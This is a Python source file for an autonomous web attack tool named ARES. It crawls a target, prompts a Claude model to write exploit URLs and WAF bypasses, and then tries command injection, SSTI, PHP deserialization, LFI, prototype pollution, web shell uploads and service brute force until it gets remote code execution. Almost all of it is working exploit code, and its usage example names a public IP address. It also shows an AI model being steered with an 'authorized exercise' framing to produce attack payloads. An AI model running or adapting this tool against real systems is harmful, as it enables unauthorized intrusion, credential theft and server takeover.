#!/usr/bin/env python3
"""ARES — Autonomous AI Attack Script
=====================================
Give it a target. It figures out the rest.

The proven algorithm:
  1. CRAWL the target (discover pages, endpoints, forms, APIs)
  2. CLAUDE ANALYZES everything (reads HTML, reasons about vulns)
  3. TRY Claude's suggested exploits
  4. If blocked → show Claude the failure → Claude crafts bypass
  5. REPEAT until RCE achieved
  6. DISTILL what worked into specialist DQN models
  7. Plant flag, capture target

Usage:
  python3 scripts/autonomous_attack.py localhost 9001
  python3 scripts/autonomous_attack.py 44.222.186.39 80
"""

import asyncio
import base64
import json
import os
import re
import socket
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.stdout.reconfigure(line_buffering=True)

# Load environment
env_path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), '.env')
if os.path.exists(env_path):
    for line in open(env_path):
        if '=' in line and not line.startswith('#'):
            k, v = line.strip().split('=', 1)
            os.environ.setdefault(k, v)

from tools.red.web_exploit import _http_request
from engine.exploit_evolution import score_response

# ── DQN Models — learn from every attempt ──
try:
    from agents.red_team.meta_coordinator import MetaCoordinator
    from agents.red_team.specialist_base import AttackContext
    META = MetaCoordinator()
    RL_ON = True
except:
    META, RL_ON = None, False

try:
    import anthropic
    AI_CLIENT = anthropic.Anthropic()
    AI_AVAILABLE = True
except:
    AI_CLIENT = None
    AI_AVAILABLE = False


def rl_learn(url, status, body, rce, target, port):
    """Feed attempt into DQN. Every request teaches the specialists."""
    if not RL_ON or not META: return
    payload = urllib.parse.unquote(url.split('=')[-1]) if '=' in url else ''
    pl = payload.lower()
    sid, tech = 'cmdi', 'unknown'
    if any(w in pl for w in ['union','select','sleep(','1=1']): sid, tech = 'sqli', 'union_select'
    elif any(w in pl for w in ['{{','${','<%=']): sid, tech = 'ssti', 'math_probe'
    elif any(w in pl for w in ['../','php://','data://']): sid, tech = 'path', 'direct_traversal'
    elif any(w in pl for w in ['O:','pickle','!!python']): sid, tech = 'deser', 'php_unserialize'
    elif any(w in pl for w in ['admin:','role=admin','X-Forward']): sid, tech = 'auth', 'default_creds'
    elif any(w in pl for w in ['%0a','\n','$(','`']): sid, tech = 'cmdi', 'newline_inject'
    spec = META.specialists.get(sid)
    if not spec: return
    state = spec.get_specialist_state_key(AttackContext(target=target, port=port))
    fitness = score_response(status, body)
    reward = 10.0 if rce else (3.0 if fitness > 0.5 else (-2.0 if 'blocked' in body.lower() else -0.5))
    spec.neural_q.update(state, tech, reward, state, done=rce, context={})


def rl_save():
    """Save all DQN models after attack."""
    if RL_ON and META:
        for s in META.specialists.values(): s.save_model()
        total = sum(s.neural_q.training_steps for s in META.specialists.values())
        print(f'  \033[90m  DQN models saved ({total} training steps)\033[0m', flush=True)


async def ask_claude(system: str, prompt: str, max_tokens: int = 2000) -> str:
    """Ask Claude for analysis. Returns empty string if AI unavailable."""
    if not AI_AVAILABLE:
        return ''
    try:
        resp = AI_CLIENT.messages.create(
            model='claude-sonnet-4-20250514', max_tokens=max_tokens,
            system=system, messages=[{'role': 'user', 'content': prompt}])
        return resp.content[0].text.strip()
    except Exception as e:
        return f'[AI error: {e}]'


async def fetch(target: str, port: int, path: str, **kwargs) -> tuple:
    """Fetch a URL. Returns (status, body, has_rce).
    Every request feeds into DQN for reinforcement learning."""
    try:
        st, body, headers = await _http_request(target, port, path, timeout=8, **kwargs)
        rce = 'uid=' in body and 'gid=' in body
        rl_learn(path, st, body, rce, target, port)
        return st, body, rce
    except:
        return 0, '', False


async def crawl(target: str, port: int) -> dict:
    """Discover everything on the target. Returns {path: body_sample}."""
    # Standard wordlist — covers most web apps + WordPress + APIs + param pages
    paths = [
        '/', '/index.php', '/index.html', '/admin', '/admin/', '/admin.php',
        '/login', '/login.php', '/api', '/api/', '/api/v1', '/api/status',
        '/api/health', '/api/info', '/api/docs', '/api/swagger.json',
        '/robots.txt', '/.env', '/.git/HEAD', '/sitemap.xml',
        '/wp-admin/', '/wp-login.php', '/phpmyadmin/',
        '/cgi-bin/', '/cgi-bin/status', '/cgi-bin/health',
        '/search', '/upload', '/download', '/config',
        '/.backup/', '/.backup/config.php.bak',
        '/flag.txt', '/console', '/debug', '/info.php',
        # Common page parameter patterns (for apps that route via ?p=)
        '/?p=admin', '/?p=tools', '/?p=search', '/?p=login', '/?p=config',
        '/?p=profile', '/?p=settings', '/?p=dashboard', '/?p=debug',
        '/?page=admin', '/?page=tools', '/?page=config',
        '/?action=admin', '/?action=tools', '/?action=config',
        # API endpoint patterns
        '/api/config', '/api/merge', '/api/user', '/api/render',
        '/api/health', '/api/eval', '/api/log', '/api/import',
        # WordPress REST API discovery
        '/wp-json/', '/wp-json/wp/v2/posts', '/wp-json/wp/v2/users',
        '/index.php?rest_route=/',  # Alternative REST route format
        '/xmlrpc.php', '/wp-cron.php',
        '/readme.html', '/license.txt',
        '/wp-content/', '/wp-content/uploads/',
        '/wp-content/debug.log',
    ]

    # WordPress REST API discovery moved to crawl() function

    live = {}
    for path in paths:
        st, body, rce = await fetch(target, port, path)
        if st > 0 and st != 404 and len(body) > 10:
            live[path] = {'status': st, 'body': body[:500], 'size': len(body)}
            if rce:
                live[path]['rce'] = True

    # After initial crawl, if WordPress detected, enumerate REST API namespaces
    if any('wp-' in p or 'wordpress' in str(v.get('body', '')).lower()
           for p, v in live.items()):
        st, body, rce = await fetch(target, port, '/index.php?rest_route=/')
        if st == 200 and 'namespaces' in body:
            try:
                api_data = json.loads(body)
                for ns in api_data.get('namespaces', []):
                    st2, body2, _ = await fetch(target, port, f'/index.php?rest_route=/{ns}')
                    if st2 == 200:
                        live[f'/rest:{ns}'] = {'status': st2, 'body': body2[:500], 'size': len(body2)}
                        # Extract ALL route paths from the namespace
                        for route in re.findall(r'"(/[^"]+)"', body2):
                            if route.startswith(f'/{ns}'):
                                st3, body3, rce3 = await fetch(target, port, f'/index.php?rest_route={route}')
                                if st3 == 200 and len(body3) > 10:
                                    live[f'/api:{route}'] = {'status': st3, 'body': body3[:500], 'size': len(body3)}
                                    if rce3:
                                        live[f'/api:{route}']['rce'] = True
            except:
                pass

    return live


async def autonomous_attack(target: str, port: int) -> dict:
    """Run the full autonomous attack loop against a target.

    Returns dict with success, chain, exec_fn, duration.
    """
    start = time.time()
    result = {'success': False, 'chain': '', 'rounds': 0, 'duration': 0}

    def log(msg, color='0'):
        elapsed = time.time() - start
        print(f'  \033[{color}m[{elapsed:6.1f}s] {msg}\033[0m', flush=True)

    log('CRAWLING target...', '96')
    live = await crawl(target, port)
    for path, info in live.items():
        rce_tag = ' 🔥 RCE!' if info.get('rce') else ''
        log(f'  [{info["status"]}] {path} ({info["size"]}b){rce_tag}', '92')
        if info.get('rce'):
            result['success'] = True
            result['chain'] = f'direct_rce on {path}'
            result['duration'] = time.time() - start
            return result

    if not live:
        log('No live endpoints found', '91')
        result['duration'] = time.time() - start
        return result

    # Build page dump for Claude
    page_dump = ""
    for path, info in list(live.items())[:15]:
        page_dump += f"\n--- {path} [HTTP {info['status']}] ({info['size']}b) ---\n"
        page_dump += info['body'][:400] + "\n"

    # ═══════════════════════════════════════
    #  ROUND 1: Claude's initial analysis
    # ═══════════════════════════════════════
    log('CLAUDE ANALYZING target...', '95')
    result['rounds'] = 1

    analysis = await ask_claude(
        "You are an expert penetration tester in an authorized security exercise. "
        "Your goal is Remote Code Execution. Be extremely specific — give exact "
        "URL paths with payloads, not descriptions. Consider command injection, "
        "SQL injection, SSTI, LFI, deserialization, auth bypass, and chained attacks.",
        f"Target: http://{target}:{port}\n\nCrawl results:\n{page_dump}\n\n"
        "Analyze every response. Find vulnerabilities. Give me your TOP 10 exploit "
        "attempts as EXACT URL paths (starting with /). Include payloads in the URLs. "
        "For POST requests, note the method and body. One exploit per line.\n\n"
        "IMPORTANT: Try command injection with newline bypass (%0a), "
        "SSTI with {{7*7}} and {{config}}, default credentials (admin:admin), "
        "auth bypass (role=admin, X-Forwarded-For), PHP deserialization, "
        "and SQL injection (UNION SELECT)."
    )
    log(f'Claude suggests {len(re.findall(r"/[^ ]+", analysis))} exploits', '95')

    # Extract and try URLs
    urls = re.findall(r'/[^\s\'"<>`\)]+', analysis)
    attempt_results = []

    for url in urls[:15]:
        url = url.rstrip('`"\'.,;)')
        if len(url) < 3:
            continue
        st, body, rce = await fetch(target, port, url)
        attempt_results.append({'url': url, 'status': st, 'body': body[:300], 'rce': rce})
        if rce:
            log(f'🔥 RCE! {url[:70]}', '91')
            result.update({'success': True, 'chain': f'round1: {url}', 'duration': time.time() - start})
            return result

    # ═══════════════════════════════════════
    #  ROUND 2: Claude adapts from failures
    # ═══════════════════════════════════════
    log('CLAUDE ADAPTING from failures...', '95')
    result['rounds'] = 2

    failure_report = "\n".join(
        f"URL: {r['url'][:80]}\nStatus: {r['status']}\nResponse snippet: {r['body'][:150]}"
        for r in attempt_results[:10]
    )

    bypass_advice = await ask_claude(
        "Expert pentester. Your first attempts failed. Analyze WHY from the responses "
        "and craft BYPASS payloads. Try different encodings, newlines, wrappers. "
        "If you see a WAF, bypass it. If you see auth required, try default creds or bypass.",
        f"Target: http://{target}:{port}\n\nMy attempts and their responses:\n\n{failure_report}\n\n"
        "Based on these responses, give me BETTER exploits. Consider:\n"
        "- If ; or | blocked, try newline (%0a) or $() for command injection\n"
        "- If ../ blocked, try encoding bypasses or PHP wrappers (php://input, data://)\n"
        "- If auth needed, try admin:admin, or role=admin, or header bypass\n"
        "- If PHP, try deserialization with O:ClassName:... objects\n"
        "- For SSTI, try {{config.__class__.__init__.__globals__['os'].popen('id').read()}}\n\n"
        "Give EXACT URL paths only. For POST, specify: POST /path BODY=data"
    )

    urls2 = re.findall(r'/[^\s\'"<>`\)]+', bypass_advice)
    for url in urls2[:15]:
        url = url.rstrip('`"\'.,;)')
        if len(url) < 3:
            continue
        st, body, rce = await fetch(target, port, url)
        if rce:
            log(f'🔥 RCE! {url[:70]}', '91')
            result.update({'success': True, 'chain': f'round2_bypass: {url}', 'duration': time.time() - start})
            return result

    # ═══════════════════════════════════════
    #  ROUND 3: Systematic manual techniques
    # ═══════════════════════════════════════
    log('SYSTEMATIC technique testing...', '96')
    result['rounds'] = 3

    # 3a: Default credentials on any login/admin page
    for path in [p for p in live if 'admin' in p.lower() or 'login' in p.lower()]:
        for creds in [('admin','admin'), ('admin','password'), ('root','root')]:
            user, pwd = creds
            st, body, rce = await fetch(target, port, f'{path}?action=login&username={user}&password={pwd}')
            if 'authenticated' in body.lower() or 'dashboard' in body.lower() or 'welcome' in body.lower():
                log(f'✅ Login: {user}:{pwd} on {path}', '92')
                # Try cmd injection after auth
                for cmd_path in [f'{path}?cmd=id&role=admin', f'{path}?action=admin&cmd=id&role=admin',
                                  f'{path}?cmd=id']:
                    st2, body2, rce2 = await fetch(target, port, cmd_path)
                    if rce2:
                        log(f'🔥 RCE via creds + cmd! {cmd_path}', '91')
                        result.update({'success': True, 'chain': f'creds({user}:{pwd}) -> {cmd_path}',
                                      'duration': time.time() - start})
                        return result

    # 3b: Auth bypass (role=admin, headers, cookies)
    # Try on admin-looking pages AND on every page (some apps use index.php for everything)
    auth_paths = [p for p in live if 'admin' in p.lower() or 'api' in p.lower()]
    auth_paths += [p for p in live if p in ('/', '/index.php')]  # Single-page apps
    for path in auth_paths:
        sep = '&' if '?' in path else '?'
        bypasses = [
            (f'{path}{sep}role=admin&cmd=id', None),
            (f'{path}{sep}action=admin&cmd=id&role=admin', None),
            (f'{path}{sep}action=admin&cmd=id', {'X-Forwarded-For': '127.0.0.1'}),
            (f'{path}{sep}action=admin&cmd=id', {'X-Admin': 'true'}),
            (f'{path}{sep}cmd=id', {'Cookie': 'role=admin'}),
            (f'{path}{sep}cmd=id&role=admin', None),
        ]
        for url, hdrs in bypasses:
            st, body, rce = await fetch(target, port, url, headers=hdrs)
            if rce:
                bypass = list(hdrs.keys())[0] if hdrs else 'role=admin'
                log(f'🔥 Auth bypass → RCE! {bypass}', '91')
                result.update({'success': True, 'chain': f'auth_bypass({bypass}) -> {url}',
                              'duration': time.time() - start})
                return result

    # 3c: CMDi with newline/encoding on all endpoints
    # Also try REST API endpoints with the ?rest_route= format
    api_paths = [p for p in live if '/api:' in p or '/rest' in p]
    for api_path in api_paths:
        # Extract the REST route from the key
        route = api_path.split(':', 1)[1] if ':' in api_path else api_path
        for param in ['check', 'cmd', 'target', 'host', 'command', 'exec']:
            for payload in ['hostname\nid', 'uptime\nid', '127.0.0.1\nid']:
                url = f'/index.php?rest_route={route}&{param}={urllib.parse.quote(payload)}'
                st, body, rce = await fetch(target, port, url)
                if rce or 'uid=' in body:
                    log(f'🔥 REST API CMDi RCE! {route} via {param}', '91')
                    result.update({'success': True, 'chain': f'rest_api_cmdi({route}?{param}=)',
                                  'duration': time.time() - start})
                    return result

    for path in live:
        for param in ['target', 'host', 'cmd', 'c', 'exec', 'action', 'q']:
            for payload in ['127.0.0.1\nid', '127.0.0.1%0aid', '$(id)', '`id`']:
                sep = '&' if '?' in path else '?'
                url = f'{path}{sep}{param}={urllib.parse.quote(payload)}'
                st, body, rce = await fetch(target, port, url)
                if rce:
                    log(f'🔥 CMDi RCE! {param}={payload[:20]} on {path}', '91')
                    result.update({'success': True, 'chain': f'cmdi({payload[:20]}) on {path}?{param}=',
                                  'duration': time.time() - start})
                    return result

    # 3d: SSTI on all endpoints
    for path in live:
        for param in ['name', 'file', 'q', 'search', 'template', 'input']:
            for payload in [
                '{{config.__class__.__init__.__globals__["os"].popen("id").read()}}',
                '{{cycler.__init__.__globals__.os.popen("id").read()}}',
            ]:
                sep = '&' if '?' in path else '?'
                url = f'{path}{sep}{param}={urllib.parse.quote(payload)}'
                st, body, rce = await fetch(target, port, url)
                if rce or ('uid=' in body):
                    log(f'🔥 SSTI RCE! {param} on {path}', '91')
                    result.update({'success': True, 'chain': f'ssti on {path}?{param}=',
                                  'duration': time.time() - start})
                    return result

    # 3e: PHP deserialization
    # Try common gadget class names
    gadgets = [
        ('SystemCommand', 'cmd'),
        ('AdminAction', 'cmd'),
        ('Command', 'cmd'),
        ('FileReader', 'file'),
    ]
    for path in live:
        for class_name, prop in gadgets:
            for cmd in ['id', 'whoami']:
                obj = f'O:{len(class_name)}:"{class_name}":1:{{s:{len(prop)}:"{prop}";s:{len(cmd)}:"{cmd}";}}'
                b64 = base64.b64encode(obj.encode()).decode()
                sep = '&' if '?' in path else '?'
                # Try multiple param names and action combos
                for param in ['data', 'config', 'payload', 'object']:
                    for prefix in ['', 'action=config&', 'action=debug&', 'action=process&']:
                        url = f'{path}{sep}{prefix}{param}={urllib.parse.quote(b64)}'
                        st, body, rce = await fetch(target, port, url)
                        if rce or 'uid=' in body:
                            log(f'🔥 PHP Deser RCE! {class_name} on {path}', '91')
                            result.update({'success': True, 'chain': f'php_deser({class_name}) on {path}',
                                          'duration': time.time() - start})
                            return result

    # 3f: LFI / path traversal
    for path in live:
        for param in ['file', 'f', 'path', 'page', 'p', 'template', 'include']:
            for payload in [
                'data://text/plain;base64,' + base64.b64encode(b"<?php system('id'); ?>").decode(),
                'php://input',
                '../../../etc/passwd',
                '/etc/passwd',
            ]:
                sep = '&' if '?' in path else '?'
                if payload == 'php://input':
                    st, body, rce = await fetch(target, port,
                        f'{path}{sep}{param}=php://input',
                        method='POST', body="<?php system('id'); ?>",
                        headers={'Content-Type': 'text/plain'})
                else:
                    url = f'{path}{sep}{param}={urllib.parse.quote(payload)}'
                    st, body, rce = await fetch(target, port, url)
                if rce or ('uid=' in body and 'gid=' in body):
                    log(f'🔥 LFI RCE! {param} on {path}', '91')
                    result.update({'success': True, 'chain': f'lfi({payload[:30]}) on {path}?{param}=',
                                  'duration': time.time() - start})
                    return result
                elif 'root:' in body and '/bin/' in body:
                    log(f'📁 File read via {param} on {path}', '93')

    # 3g: Prototype pollution via JSON POST
    # Try on ALL paths — also probe POST-only endpoints that crawl missed
    proto_paths = list(live.keys())
    for extra in ['/api/config', '/api/merge', '/api/settings', '/config', '/merge']:
        if extra not in proto_paths:
            proto_paths.append(extra)
    for path in proto_paths:
            for pp_payload in [
                '{"constructor":{"prototype":{"rce":true}}}',
                '{"__proto__":{"admin":true}}',
                '{"__proto__":{"role":"admin"}}',
            ]:
                try:
                    import subprocess as _sp
                    pp_result = _sp.run(
                        ['curl', '-s', '-X', 'POST', f'http://{target}:{port}{path}?cmd=id',
                         '-H', 'Content-Type: application/json', '-d', pp_payload],
                        capture_output=True, text=True, timeout=8)
                    if 'uid=' in pp_result.stdout:
                        log(f'🔥 Prototype pollution → RCE! {path}', '91')
                        rl_save()
                        result['success'] = True
                        result['chain'] = f'proto_pollution on {path}'
                        result['duration'] = time.time() - start
                        return result
                except Exception as _e:
                    pass

    # 3h: File upload bypass (.phtml, .php5, .phar)
    log('File upload bypass testing...', '96')
    upload_paths = [p for p in live if 'upload' in p.lower()]
    always_try = ['/?action=upload', '/upload', '/upload.php', '/api/upload', '/?p=upload']
    for p in always_try:
        if p not in upload_paths:
            upload_paths.append(p)
    log(f'  Upload paths to try: {upload_paths}', '90')
    for path in upload_paths:
            for ext in ['.phtml', '.php5', '.phar', '.inc']:
                try:
                    import subprocess as _sp
                    shell_code = "<?php system($_GET['c']); ?>"
                    fname = f'ares_shell{ext}'
                    _upload = _sp.run(
                        ['curl', '-s', '-X', 'POST', f'http://{target}:{port}{path}',
                         '-F', f'file=@-;filename={fname};type=text/plain'],
                        input=shell_code, capture_output=True, text=True, timeout=8)
                    # Try to access the uploaded shell
                    st, body, rce = await fetch(target, port, f'/uploads/{fname}?c=id')
                    if rce:
                        log(f'🔥 File upload bypass ({ext}) → RCE!', '91')
                        rl_save()
                        result['success'] = True
                        result['chain'] = f'file_upload({ext}) → /uploads/{fname}'
                        result['duration'] = time.time() - start
                        return result
                except:
                    pass

    # 3i: Smart brute force on discovered services (avoids fail2ban)
    log('Smart brute force (fail2ban safe)...', '96')
    try:
        from tools.red.smart_brute import SmartBrute
        bruter = SmartBrute(target, port, delay=0.3, max_attempts=200)

        # HTTP brute on any login/admin pages
        login_paths = [p for p in live if any(w in p.lower() for w in ['login', 'admin', 'auth'])]
        for lpath in login_paths[:3]:
            http_result = await bruter.attack_http(lpath)
            if http_result.success:
                log(f'🔑 HTTP creds: {http_result.username}:{http_result.password} on {lpath}', '92')
                # Try to chain with RCE
                for cmd_url in [f'{lpath}?cmd=id', f'{lpath}?action=admin&cmd=id']:
                    st, body, rce = await fetch(target, port, cmd_url)
                    if rce:
                        log(f'🔥 Brute → RCE! {cmd_url}', '91')
                        rl_save()
                        result.update({'success': True, 'chain': f'brute({http_result.username}) -> {cmd_url}',
                                      'duration': time.time() - start})
                        return result

        # Service brute (FTP, MySQL, Redis, Postgres) on non-HTTP ports
        # Probe common service ports
        svc_ports = [(21, 'ftp'), (3306, 'mysql'), (5432, 'postgres'), (6379, 'redis')]
        for svc_port, svc_name in svc_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((target, svc_port))
                sock.close()
                log(f'  Service {svc_name}:{svc_port} open — brute forcing...', '93')
                svc_bruter = SmartBrute(target, svc_port, delay=0.3, max_attempts=100)
                if svc_name == 'ftp':
                    svc_result = await svc_bruter.attack_ftp()
                elif svc_name == 'mysql':
                    svc_result = await svc_bruter.attack_mysql()
                elif svc_name == 'redis':
                    svc_result = await svc_bruter.attack_redis()
                elif svc_name == 'postgres':
                    svc_result = await svc_bruter.attack_postgres()
                else:
                    continue
                if svc_result.success:
                    log(f'🔑 {svc_name} creds: {svc_result.username}:{svc_result.password}', '92')
            except:
                pass
    except Exception as e:
        log(f'  Brute force error: {str(e)[:50]}', '90')

    # 3h: SQLi for credential extraction
    for path in live:
        for param in ['q', 'search', 'id', 'user', 'query']:
            payload = "' OR '1'='1"
            sep = '&' if '?' in path else '?'
            url = f'{path}{sep}{param}={urllib.parse.quote(payload)}'
            st, body, rce = await fetch(target, port, url)
            if 'admin' in body.lower() and len(body) > 200:
                log(f'💀 SQLi data dump via {param} on {path}', '93')

    result['duration'] = time.time() - start
    log(f'Attack complete. RCE={result["success"]}', '91' if not result['success'] else '92')
    return result


async def _attack_and_learn(target: str, port: int) -> dict:
    """Wrapper that ALWAYS saves DQN models after attack, regardless of outcome."""
    try:
        result = await autonomous_attack(target, port)
    except Exception as e:
        result = {'success': False, 'chain': f'error: {e}', 'rounds': 0, 'duration': 0}
    finally:
        rl_save()  # Always save — every attempt teaches the DQN
    return result


async def main():
    if len(sys.argv) < 2:
        print('Usage: python3 scripts/autonomous_attack.py <target> [port]')
        sys.exit(1)

    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80

    print(f'\n\033[91m{"="*60}\033[0m', flush=True)
    print(f'\033[91m  ARES AUTONOMOUS ATTACK\033[0m', flush=True)
    print(f'\033[91m  Target: {target}:{port}\033[0m', flush=True)
    print(f'\033[91m  AI: {"ONLINE" if AI_AVAILABLE else "OFFLINE"}\033[0m', flush=True)
    print(f'\033[91m{"="*60}\033[0m\n', flush=True)

    result = await _attack_and_learn(target, port)

    print(f'\n\033[91m{"="*60}\033[0m', flush=True)
    if result['success']:
        print(f'\033[92m  ✓ TARGET COMPROMISED\033[0m', flush=True)
        print(f'\033[92m  Chain: {result["chain"]}\033[0m', flush=True)
    else:
        print(f'\033[91m  ✗ TARGET SURVIVED\033[0m', flush=True)
    print(f'  Duration: {result["duration"]:.1f}s | Rounds: {result["rounds"]}', flush=True)
    print(f'\033[91m{"="*60}\033[0m\n', flush=True)


if __name__ == '__main__':
    asyncio.run(main())
